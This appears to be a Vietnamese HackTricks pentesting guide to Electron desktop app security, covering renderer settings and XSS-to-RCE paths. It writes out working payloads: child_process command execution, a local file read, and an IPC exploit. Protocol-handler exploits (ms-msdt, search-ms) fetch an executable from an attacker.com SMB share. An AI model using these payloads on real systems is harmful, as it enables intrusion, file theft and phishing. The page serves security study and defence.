# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Ứng dụng Electron trên máy tính để bàn

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Giới thiệu

Electron kết hợp một tiến trình chính **Node.js** có đặc quyền với các tiến trình renderer **Chromium**. Electron không phải là trình duyệt web: mã ứng dụng có thể chủ động cung cấp các khả năng như truy cập hệ thống tệp và shell, vì vậy việc tải nội dung không đáng tin cậy đòi hỏi thiết kế ranh giới chặt chẽ hơn so với một trang web thông thường.<sup>[[21]](#references)</sup>

Mã ứng dụng Electron thường được đóng gói trong một kho lưu trữ `.asar`. Hãy giải nén kho lưu trữ này trước khi xem xét mã nguồn:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

`package.json` của ứng dụng xác định điểm vào chính. Tệp đó thường tạo các cửa sổ renderer và thiết lập `webPreferences` nhạy cảm về bảo mật của chúng.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron có hai loại tiến trình chính:

- Tiến trình chính (có quyền truy cập đầy đủ vào NodeJS)
- Tiến trình kết xuất (nên bị hạn chế quyền truy cập NodeJS vì lý do bảo mật)

![Ứng dụng Electron trên máy tính để bàn - Giới thiệu: Tiến trình kết xuất (nên bị hạn chế quyền truy cập NodeJS vì lý do bảo mật)](<../../images/image (182).png>)

Một **tiến trình kết xuất** sẽ là một cửa sổ trình duyệt tải một tệp:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**main process** cấu hình từng tiến trình renderer, thường là khi tạo một `BrowserWindow`. Các cài đặt bảo mật giúp giảm khả năng việc xâm phạm renderer dẫn đến thực thi mã native, nhưng không khiến nội dung không đáng tin cậy tự thân trở nên an toàn.<sup>[[21]](#references)[[22]](#references)</sup>

Xem xét ít nhất các tùy chọn renderer sau:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** mặc định là `false`. Bật tùy chọn này sẽ cấp cho JavaScript của renderer quyền truy cập vào các API của Node.js và cũng vô hiệu hóa sandbox của renderer đó.
- **`contextIsolation`** mặc định là `true`. Tùy chọn này tách biệt ngữ cảnh JavaScript của trang khỏi ngữ cảnh được các script preload và các thành phần nội bộ của Electron sử dụng.
- **`preload`** không có đường dẫn mặc định. Một script preload được cấu hình sẽ chạy trước các script của trang và có thể cung cấp các API có phạm vi giới hạn thông qua `contextBridge`.
- **`sandbox`** mặc định là `true` kể từ Electron 20. Tùy chọn này hạn chế quyền truy cập của renderer vào tài nguyên hệ điều hành; đặt `nodeIntegration: true` sẽ vô hiệu hóa nó.
- **`nodeIntegrationInWorker`** mặc định là `false` và kiểm soát việc tích hợp Node.js trong Web Workers.
- **`nodeIntegrationInSubFrames`** mặc định là `false`.
  - Nếu **`nodeIntegration`** được **bật**, điều này sẽ cho phép sử dụng **các API của Node.js** trong các trang web được **tải trong iframe** bên trong một ứng dụng Electron.
  - Nếu **`nodeIntegration`** được **tắt**, thì các preload sẽ được tải trong iframe

Ví dụ về cấu hình:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Một số **payload RCE** từ [đây](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Xử lý cửa sổ bật lên trong bản xem trước được nhúng

Khi một ứng dụng Electron nhúng HTML có thể chạy script và chỉ vá `window.open` trong bản xem trước, một khung con mới được tạo vẫn có thể để lộ API bật lên chưa được sửa đổi. Trong ứng dụng ChatGPT Classic được báo cáo, lệnh gọi đó đã mở một cửa sổ bật lên mà không cần thao tác của người dùng. Đây là vấn đề riêng của ứng dụng khách này, và bản xem trước sau đó đã được sửa. Xem [kỹ thuật bật cửa sổ bật lên từ khung con](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) để biết các điều kiện tiên quyết của sandbox và ví dụ.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Bắt lưu lượng

Sửa đổi cấu hình start-main và thêm việc sử dụng một proxy, chẳng hạn như:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Truy vết ranh giới tĩnh từ ASAR đến native bằng REA

**REA** có thể đọc ASAR hoặc thư mục ứng dụng đã giải nén mà không thực thi bootstrap JavaScript của ứng dụng. Đồ thị ứng dụng của REA ghi lại các điểm vào của gói, mô-đun được đóng gói, thiết lập `BrowserWindow` và preload, các thành viên `contextBridge`, đăng ký IPC, yêu cầu tiện ích bổ sung native và danh tính source map. Đây là điểm khởi đầu để truy vết một khả năng được hiển thị cho renderer đến trình xử lý có đặc quyền trong tiến trình chính.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Đối với một chuỗi tính năng dạng literal, hãy truyền toàn bộ bản ghi Evidence dưới dạng `application` và thay seed bằng một giá trị được quan sát thấy trong mục tiêu:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Quy trình `trace_application_feature` tương tự cũng chấp nhận một thành viên API literal, kênh IPC hoặc module đã quan sát được làm điểm khởi đầu. Kiểm tra đường dẫn handler thu được, các ứng viên xác thực và điểm bàn giao native dựa trên các vị trí mã nguồn được trả về. Một lệnh `invoke` từ renderer chỉ ghép cặp với đúng một ứng viên `ipcMain.handle`/`handleOnce` duy nhất trên cùng một kênh literal chính xác; tương tự, `send` cần có đúng một ứng viên `ipcMain.on`/`once`/`addListener` duy nhất. Các handler động hoặc trùng lặp vẫn chưa được xác định. Một thành viên `.node` được yêu cầu không phải là một native export đã xác minh; Evidence từ Hopper/Ghidra dùng để đối chiếu phải có cùng digest hiện vật trước khi đưa ra kết luận đó. Khả năng tiếp cận tĩnh cũng không chứng minh rằng đường dẫn đó đã được thực thi.<sup>[[24]](#references)[[25]](#references)</sup>

Để tìm hiểu ranh giới tin cậy renderer-to-main và việc xác thực handler, xem [RCE Electron contextIsolation qua IPC](electron-contextisolation-rce-via-ipc.md).

Để tìm hiểu các bước tiếp theo về native gắn với provider, xem [Công cụ đảo ngược & Các phương pháp cơ bản](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Bề mặt tấn công của tính năng tự động cập nhật Electron

Để tìm hiểu về tính toàn vẹn của release feed, rollback, nhầm lẫn kênh đã ký và TOCTOU của tệp staging, xem [Ranh giới tin cậy của tính năng tự động cập nhật Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Chèn mã cục bộ vào Electron

Khi có quyền ghi cục bộ hoặc truy cập bằng công cụ đo đạc vào ứng dụng đã cài đặt, xem [Chèn mã cục bộ vào Electron và can thiệp snapshot](electron-local-code-injection-and-snapshot-tampering.md) để tìm hiểu các đường dẫn ASAR/main-process và snapshot V8, cùng các liên kết dành riêng cho từng hệ điều hành.

## RCE: XSS + nodeIntegration

Nếu **nodeIntegration** được đặt thành **on**, JavaScript của trang web có thể dễ dàng sử dụng các tính năng của Node.js chỉ bằng cách gọi `require()`. Ví dụ, cách thực thi ứng dụng calc trên Windows là:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Tập lệnh được chỉ định trong cài đặt này sẽ **được tải trước các tập lệnh khác trong renderer**, vì vậy nó có **quyền truy cập không giới hạn vào các API của Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Do đó, tập lệnh có thể xuất các tính năng của Node sang các trang:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Nếu `contextIsolation` được bật, cách này sẽ không hoạt động**

## RCE: XSS + contextIsolation

_**contextIsolation**_ giới thiệu **các ngữ cảnh tách biệt giữa tập lệnh của trang web và mã JavaScript nội bộ của Electron**, để việc thực thi JavaScript của mỗi mã không ảnh hưởng lẫn nhau. Đây là một tính năng cần thiết để loại bỏ khả năng xảy ra RCE.

Nếu các ngữ cảnh không được cô lập, kẻ tấn công có thể:

1. Thực thi **JavaScript tùy ý trong renderer** (XSS hoặc điều hướng đến các trang web bên ngoài)
2. **Ghi đè phương thức tích hợp sẵn** được sử dụng trong preload hoặc mã nội bộ của Electron để hàm của kẻ tấn công được sử dụng
3. **Kích hoạt** việc sử dụng **hàm đã bị ghi đè**
4. RCE?

Có 2 vị trí mà các phương thức tích hợp sẵn có thể bị ghi đè: trong mã preload hoặc trong mã nội bộ của Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Vượt qua sự kiện nhấp chuột

Nếu có các hạn chế được áp dụng khi bạn nhấp vào một liên kết, bạn có thể vượt qua chúng **bằng cách nhấp chuột giữa** thay vì nhấp chuột trái thông thường

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE thông qua shell.openExternal

Để biết thêm thông tin về các ví dụ này, hãy xem [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) và [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Khi triển khai ứng dụng desktop Electron, việc đảm bảo các cài đặt chính xác cho `nodeIntegration` và `contextIsolation` là rất quan trọng. Đã được xác lập rằng **thực thi mã từ xa (RCE) phía máy khách** nhắm vào các tập lệnh preload hoặc mã gốc của Electron từ tiến trình chính sẽ được ngăn chặn hiệu quả khi áp dụng các cài đặt này.

Khi người dùng tương tác với các liên kết hoặc mở cửa sổ mới, một số trình lắng nghe sự kiện nhất định sẽ được kích hoạt; chúng đóng vai trò then chốt đối với bảo mật và chức năng của ứng dụng:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Các listener này được **ứng dụng desktop ghi đè** để triển khai **logic nghiệp vụ** của riêng ứng dụng. Ứng dụng đánh giá xem một liên kết được điều hướng đến có nên được mở bên trong ứng dụng hay trong trình duyệt web bên ngoài. Quyết định này thường được đưa ra thông qua một hàm, `openInternally`. Nếu hàm này trả về `false`, điều đó cho biết liên kết nên được mở bên ngoài bằng hàm `shell.openExternal`.

**Dưới đây là mã giả đơn giản hóa:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Các biện pháp bảo mật tốt nhất cho Electron JS khuyến cáo không chấp nhận nội dung không đáng tin cậy bằng hàm `openExternal`, vì điều này có thể dẫn đến RCE thông qua nhiều giao thức khác nhau. Các hệ điều hành hỗ trợ nhiều giao thức có thể kích hoạt RCE. Để xem các ví dụ chi tiết và giải thích thêm về chủ đề này, bạn có thể tham khảo [tài liệu này](https://positive.security/blog/url-open-rce#windows-10-19042), trong đó có các ví dụ về giao thức Windows có thể khai thác lỗ hổng này.<sup>[[10]](#references)</sup>

Trên macOS, có thể khai thác hàm `openExternal` để thực thi các lệnh tùy ý, chẳng hạn như `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Các ví dụ về khai thác giao thức Windows bao gồm:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC preload dễ bị tấn công + shell.openExternal

Lỗ hổng này được tìm thấy trong **[báo cáo này](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** là một **tính năng đã lỗi thời** cho phép sử dụng **NodeJS** trong **tiến trình renderer**. Tính năng này nên được tắt vì nó cho phép tải một tập lệnh vào bên trong ngữ cảnh preload như sau:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Do đó, kẻ tấn công tải được một trang bất kỳ có thể sử dụng thẻ đó để **tải một preload script bất kỳ**.

Sau đó, preload script này bị lạm dụng để gọi một **dịch vụ IPC dễ bị tấn công (`skype-new-window`)**, dịch vụ này gọi gọi **`shell.openExternal`** để đạt được RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Đọc tệp nội bộ: XSS + contextIsolation

**Tắt `contextIsolation` cho phép sử dụng thẻ `<webview>`**, tương tự như `<iframe>`, để đọc và trích xuất các tệp cục bộ. Một ví dụ được đưa ra cho thấy cách khai thác lỗ hổng này để đọc nội dung của các tệp nội bộ:<sup>[[2]](#references)</sup>

![RCE: webviewTag + preload IPC dễ bị tấn công + shell.openExternal - Đọc tệp nội bộ: XSS + contextIsolation: Tắt contextIsolation cho phép sử dụng các thẻ , tương tự như , để...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Ngoài ra, một phương pháp khác để **đọc tệp nội bộ** cũng được chia sẻ, qua đó nêu bật một lỗ hổng đọc tệp cục bộ nghiêm trọng trong ứng dụng desktop Electron. Phương pháp này bao gồm việc chèn một tập lệnh để khai thác ứng dụng và trích xuất dữ liệu:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium cũ**

Nếu phiên bản **Chromium** được đóng gói cùng ứng dụng đã cũ và có các lỗ hổng đã biết, có thể khai thác nó để biến XSS thành RCE.<sup>[[20]](#references)</sup>\
Bạn có thể xem ví dụ trong **bài viết phân tích** này: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Lừa đảo qua XSS bằng cách vượt qua regex URL nội bộ**

Nếu bạn tìm thấy XSS nhưng **không thể kích hoạt RCE hoặc đánh cắp các tệp nội bộ**, bạn vẫn có thể thử **đánh cắp thông tin đăng nhập bằng cách lừa đảo**.<sup>[[1]](#references)</sup>

Trước tiên, hãy kiểm tra mã frontend để xác định điều gì xảy ra khi một URL mới được mở:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Lệnh gọi **`openInternally`** quyết định liệu một liên kết của nền tảng sẽ mở trong **cửa sổ desktop** hay một tài nguyên của bên thứ ba sẽ mở trong trình duyệt hệ thống.

Nếu regex danh sách cho phép URL của hàm có thể bị vượt qua—chẳng hạn vì dấu chấm trong tên máy chủ không được escape—kẻ tấn công có thể lợi dụng XSS để mở một lời nhắc thông tin xác thực có vẻ đáng tin cậy trên cơ sở hạ tầng do kẻ tấn công kiểm soát:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Giao thức `file://`

Như đã đề cập trong [hướng dẫn bảo mật Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), các trang chạy trên **`file://`** có quyền truy cập tệp rộng. Do đó, **XSS có thể được dùng để tải các tệp tùy ý** từ máy của người dùng. Một **custom protocol** được thiết kế đúng cách có thể giới hạn quyền truy cập vào một tập hợp tệp cụ thể.<sup>[[21]](#references)</sup>

Để biết về một cách vượt qua phạm vi tệp trong ngữ cảnh worker riêng biệt ở các bản xem trước của trợ lý máy tính để bàn, hãy xem [Ranh giới tin cậy của trình duyệt nhúng trong trợ lý AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Module Remote

Module Remote của Electron cho phép **các tiến trình renderer truy cập API của tiến trình main**, tạo điều kiện giao tiếp trong ứng dụng Electron. Tuy nhiên, việc bật module này gây ra những rủi ro bảo mật đáng kể. Nó mở rộng bề mặt tấn công của ứng dụng, khiến ứng dụng dễ bị tổn thương hơn trước các lỗ hổng như tấn công cross-site scripting (XSS).

> [!TIP]
> Mặc dù module **remote** cung cấp một số API từ tiến trình main cho các tiến trình renderer, nhưng chỉ lạm dụng các thành phần này thì không dễ dàng dẫn đến RCE. Tuy nhiên, các thành phần này có thể làm lộ thông tin nhạy cảm.

> [!WARNING]
> Nhiều ứng dụng vẫn sử dụng module remote theo cách **đòi hỏi phải bật NodeIntegration** trong tiến trình renderer, đây là một **rủi ro bảo mật rất lớn**.

Module `remote` tích hợp sẵn của Electron đã bị phản đối rồi sau đó bị loại bỏ; các ứng dụng vẫn cần mô hình này có thể sử dụng gói riêng `@electron/remote`. Do các hệ quả về bảo mật và hiệu năng, hãy tránh cung cấp các khả năng kiểu remote cho những renderer không đáng tin cậy.

Với `@electron/remote`, trước tiên phải **khởi tạo module này trong tiến trình main**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Sau đó, tiến trình renderer có thể nhập các đối tượng từ mô-đun:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Bài **[đăng trên blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** chỉ ra một số **hàm** thú vị được đối tượng **`app`** từ mô-đun remote cung cấp:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Khởi động lại** ứng dụng bằng cách **thoát** khỏi phiên bản hiện tại và **khởi chạy** một phiên bản mới. Hữu ích khi **cập nhật ứng dụng** hoặc có **thay đổi trạng thái** đáng kể.
- **`app.setAppLogsPath([path])`**  
   - **Xác định** hoặc **tạo** thư mục để lưu **log ứng dụng**. Có thể **truy xuất** hoặc **sửa đổi** log bằng cách sử dụng **`app.getPath()`** hoặc **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Đăng ký** tệp thực thi hiện tại làm **trình xử lý mặc định** cho một **giao thức** được chỉ định. Bạn có thể cung cấp **đường dẫn tùy chỉnh** và **đối số** nếu cần.
- **`app.setUserTasks(tasks)`**  
   - **Thêm** tác vụ vào **danh mục Tasks** trong **Jump List** (trên Windows). Mỗi tác vụ có thể kiểm soát cách ứng dụng được **khởi chạy** hoặc **đối số** nào được truyền vào.
- **`app.importCertificate(options, callback)`**  
   - **Nhập** **chứng chỉ PKCS#12** vào **kho chứng chỉ** của hệ thống (chỉ Linux). Có thể sử dụng **callback** để xử lý kết quả.
- **`app.moveToApplicationsFolder([options])`**  
   - **Di chuyển** ứng dụng vào **thư mục Applications** (trên macOS). Giúp đảm bảo **cài đặt theo tiêu chuẩn** cho người dùng Mac.
- **`app.setJumpList(categories)`**  
   - **Thiết lập** hoặc **xóa** **Jump List tùy chỉnh** trên **Windows**. Bạn có thể chỉ định **danh mục** để sắp xếp cách các tác vụ hiển thị với người dùng.
- **`app.setLoginItemSettings(settings)`**  
   - **Cấu hình** những **tệp thực thi** sẽ khởi chạy khi **đăng nhập** cùng với các **tùy chọn** của chúng (chỉ macOS và Windows).
  
Ví dụ:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Mô-đun systemPreferences

**API chính** để truy cập các tùy chọn hệ thống và **phát ra các sự kiện hệ thống** trong Electron. Các phương thức như **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** và **setUserDefault** đều **thuộc** mô-đun này.

**Ví dụ sử dụng:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Lắng nghe** các **thông báo macOS gốc** bằng NSDistributedNotificationCenter.  
* Trước **macOS Catalina**, bạn có thể nghe lén **tất cả** thông báo phân tán bằng cách truyền **nil** cho CFNotificationCenterAddObserver.  
* Sau **Catalina / Big Sur**, các ứng dụng sandbox vẫn có thể **đăng ký nhận** **nhiều sự kiện** (ví dụ: **khóa/mở khóa màn hình**, **gắn ổ đĩa**, **hoạt động mạng**, v.v.) bằng cách đăng ký thông báo **theo tên**.

### **getUserDefault / setUserDefault**

* **Giao tiếp** với **NSUserDefaults**, nơi lưu trữ các tùy chọn **ứng dụng** hoặc **toàn cục** trên macOS.
    
* **getUserDefault** có thể **truy xuất** thông tin nhạy cảm, chẳng hạn như **vị trí tệp gần đây** hoặc **vị trí địa lý của người dùng**.
    
* **setUserDefault** có thể **sửa đổi** các tùy chọn này, có khả năng ảnh hưởng đến **cấu hình** của ứng dụng.
    
* Trong các **phiên bản Electron cũ hơn** (trước v8.3.0), chỉ có **bộ tiêu chuẩn** của NSUserDefaults là **có thể truy cập**.

## Shell.showItemInFolder

Hàm này hiển thị tệp được chỉ định trong trình quản lý tệp. Trên các nền tảng và phiên bản bị ảnh hưởng, thao tác đó **có thể tự động thực thi tệp**.

Để biết thêm thông tin, hãy xem [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## Content Security Policy

Các ứng dụng Electron nên có **Content Security Policy (CSP)** để **ngăn chặn các cuộc tấn công XSS**. **CSP** là một **tiêu chuẩn bảo mật** giúp **ngăn chặn** việc **thực thi** **mã không đáng tin cậy** trong trình duyệt.

CSP thường được **cấu hình** trong tệp **`main.js`** hoặc trong mẫu **`index.html`**, với CSP nằm bên trong một **thẻ meta**.

Để biết thêm thông tin, hãy xem:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP của Webview + tin cậy postMessage + tải tệp cục bộ (VS Code 1.63)

Chuỗi khai thác thực tế này ảnh hưởng đến Visual Studio Code 1.63 (CVE-2021-43908) và minh họa cách một lỗ hổng XSS duy nhất do markdown gây ra trong webview có thể được nâng cấp thành RCE toàn diện khi CSP, postMessage và các trình xử lý scheme bị cấu hình sai. PoC công khai: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Tổng quan về chuỗi khai thác
- XSS đầu tiên thông qua CSP của webview: CSP được tạo ra bao gồm `style-src 'self' 'unsafe-inline'`, cho phép chèn mã dựa trên inline/style trong ngữ cảnh `vscode-webview://`. Payload gửi beacon đến `/stealID` để lấy cắp extensionId của webview mục tiêu.
- Tạo URL webview mục tiêu: Dùng ID bị rò rỉ để tạo URL `vscode-webview://<extensionId>/.../<publicUrl>`.
- XSS thứ hai thông qua việc tin cậy postMessage: Webview bên ngoài tin cậy `window.postMessage` mà không kiểm tra nghiêm ngặt origin/type, đồng thời tải HTML do kẻ tấn công tạo ra với `allowScripts: true`.
- Tải tệp cục bộ thông qua việc viết lại scheme/path: Payload viết lại `file:///...` thành `vscode-file://vscode-app/...` và thay `exploit.md` bằng `RCE.html`, lợi dụng việc xác thực đường dẫn yếu để tải một tài nguyên cục bộ có đặc quyền.
- RCE trong ngữ cảnh cho phép Node: HTML được tải thực thi khi các API của Node khả dụng, dẫn đến việc thực thi lệnh hệ điều hành.

Ví dụ về primitive RCE trong ngữ cảnh cuối cùng
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Đọc thêm về các vấn đề tin cậy với postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: phím tắt webview giả lập + cầu nối lệnh extension khai báo

Một lớp thoát webview khác của VS Code xuất hiện vào tháng 6 năm 2026: **JavaScript không đáng tin cậy bên trong webview notebook/preview có thể giả lập các phím tắt toàn cục có đặc quyền** vì preload của webview chuyển tiếp dữ liệu `keydown` đến workbench của máy chủ, và máy chủ xử lý dữ liệu đó như đầu vào thực của người dùng.<sup>[[14]](#references)</sup>

Đây là một phần trong lịch sử rộng hơn của các cuộc tấn công vào ranh giới tin cậy của IDE, trong đó nội dung do dự án kiểm soát tiếp cận các tính năng của trình soạn thảo có đặc quyền.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Lỗi ranh giới

Nếu một webview sandbox/cross-origin sao chép các trường bàn phím do kẻ tấn công kiểm soát (`key`, `code`, `keyCode`, modifiers, `repeat`) vào một cầu nối `postMessage`/message-port có đặc quyền **mà không kiểm tra `event.isTrusted`**, JavaScript bên trong webview có thể thực thi các phím tắt của workbench với:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Điều này đặc biệt hữu ích khi trình duyệt **chặn thao tác gõ phím mô phỏng**. Các sự kiện phím được tạo bằng script thường **không thể nhập văn bản tùy ý vào các phần tử HTML `<input>`**, nhưng chúng vẫn kích hoạt các phím tắt xử lý trực tiếp `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Các kiểu lạm dụng thực tế

- **Lạm dụng giao diện hướng đến phím tắt:** nhắm đến các phím tắt toàn cục như chấp nhận thông báo, điều hướng bảng lệnh, kích hoạt nút đang được focus hoặc di chuyển trong menu thay vì cố gắng nhập lệnh.
